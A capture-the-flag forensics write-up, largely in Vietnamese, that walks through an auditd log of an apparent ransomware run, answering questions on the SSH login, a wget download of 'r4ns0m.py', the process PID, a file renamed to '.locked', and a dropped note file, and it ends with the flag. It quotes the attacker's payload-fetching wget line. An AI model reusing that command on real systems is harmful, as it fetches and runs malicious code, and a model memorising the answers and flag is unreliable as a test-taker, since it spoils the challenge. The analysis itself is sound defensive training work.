## Log Log Log

1:What was the source IP address of the successful SSH login?

tìm các kết nối sucess trong file

thấy kết nối thành công từ ip : `10.81.3.1`

`type=USER_AUTH msg=audit(1796403079.725:623): pid=6120 uid=0 auid=4294967295 ses=4294967295 subj=unconfined msg='op=PAM:authentication grantors=pam_permit,pam_cap acct="ubuntu" exe="/usr/sbin/sshd" hostname=10.81.3.1 addr=10.81.3.1 terminal=ssh res=success'UID="root" AUID="unset"`

2: Which user account successfully logged in via SSH?

ở trên ta thấy acct="ubuntu"
vậy user là `ubuntu`

3: What full URL was passed to the wget command?

câu hỏi yêu cầu ta tìm URL vậy ta tìm key 'http' trong file:

`type=EXECVE msg=audit(1796403124.703:681): argc=2 a0="wget" a1="http://172.22.85.56:8000/r4ns0m.py"`

URL: `http://172.22.85.56:8000/r4ns0m.py`

4: A malicious Python script was executed. What was the PID of the process that ran it?

Đọc xuống dưới một đoạn ta thấy

```
type=SYSCALL msg=audit(1796403131.900:685): arch=c000003e syscall=82 success=yes exit=0 a0=7689f5e09ef0 a1=7689f5e09db0 a2=0 a3=7689f66189b8 items=4 ppid=6163 pid=6192 auid=1000 uid=1000 gid=1000 euid=1000 suid=1000 fsuid=1000 egid=1000 sgid=1000 fsgid=1000 tty=pts1 ses=8 comm="python3" exe="/usr/bin/python3.12" subj=unconfined key=(null)ARCH=x86_64 SYSCALL=rename AUID="ubuntu" UID="ubuntu" GID="ubuntu" EUID="ubuntu" SUID="ubuntu" FSUID="ubuntu" EGID="ubuntu" SGID="ubuntu" FSGID="ubuntu"
```

log này ghi lại lệnh chạy python3 với pid là `6192`

5: A file on the Desktop was renamed. What were its original and new filenames?

tìm "rename" trong log và đọc xung quanh đó


```
type=SYSCALL msg=audit(1796403131.900:685): arch=c000003e syscall=82 success=yes exit=0 a0=7689f5e09ef0 a1=7689f5e09db0 a2=0 a3=7689f66189b8 items=4 ppid=6163 pid=6192 auid=1000 uid=1000 gid=1000 euid=1000 suid=1000 fsuid=1000 egid=1000 sgid=1000 fsgid=1000 tty=pts1 ses=8 comm="python3" exe="/usr/bin/python3.12" subj=unconfined key=(null)ARCH=x86_64 SYSCALL=rename AUID="ubuntu" UID="ubuntu" GID="ubuntu" EUID="ubuntu" SUID="ubuntu" FSUID="ubuntu" EGID="ubuntu" SGID="ubuntu" FSGID="ubuntu"
type=CWD msg=audit(1796403131.900:685): cwd="/home/ubuntu"
type=PATH msg=audit(1796403131.900:685): item=0 name="/home/ubuntu/Desktop/" inode=1310733 dev=08:02 mode=040755 ouid=1000 ogid=1000 rdev=00:00 nametype=PARENT cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0OUID="ubuntu" OGID="ubuntu"
type=PATH msg=audit(1796403131.900:685): item=1 name="/home/ubuntu/Desktop/" inode=1310733 dev=08:02 mode=040755 ouid=1000 ogid=1000 rdev=00:00 nametype=PARENT cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0OUID="ubuntu" OGID="ubuntu"
type=PATH msg=audit(1796403131.900:685): item=2 name="/home/ubuntu/Desktop/baitapvenha.txt" inode=1311309 dev=08:02 mode=0100664 ouid=1000 ogid=1000 rdev=00:00 nametype=DELETE cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0OUID="ubuntu" OGID="ubuntu"
type=PATH msg=audit(1796403131.900:685): item=3 name="/home/ubuntu/Desktop/baitapvenha.txt.locked" inode=1311309 dev=08:02 mode=0100664 ouid=1000 ogid=1000 rdev=00:00 nametype=CREATE cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0OUID="ubuntu" OGID="ubuntu"
type=PROCTITLE msg=audit(1796403131.900:685): proctitle=707974686F6E330072346E73306D2E7079~
```

ta thấy file baitapvenha.txt bị đổi tên thành baitapvenha.txt.locked

đáp án: baitapvenha.txt,baitapvenha.txt.locked

6: The Python process created another file on the Desktop. What was its filename?

đọc xuống dưới một chút ta thấy file ở Desktop

`type=PATH msg=audit(1796403131.900:686): item=1 name="/home/ubuntu/Desktop/duahettienday.txt" inode=1311337 dev=08:02 mode=0100664 ouid=1000 ogid=1000 rdev=00:00 nametype=CREATE cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0OUID="ubuntu" OGID="ubuntu"`

đáp án: duahettienday.txt

Flag: **W1{auditd_log_1s_us3ful_f0r_SOC_r1gh7?}**
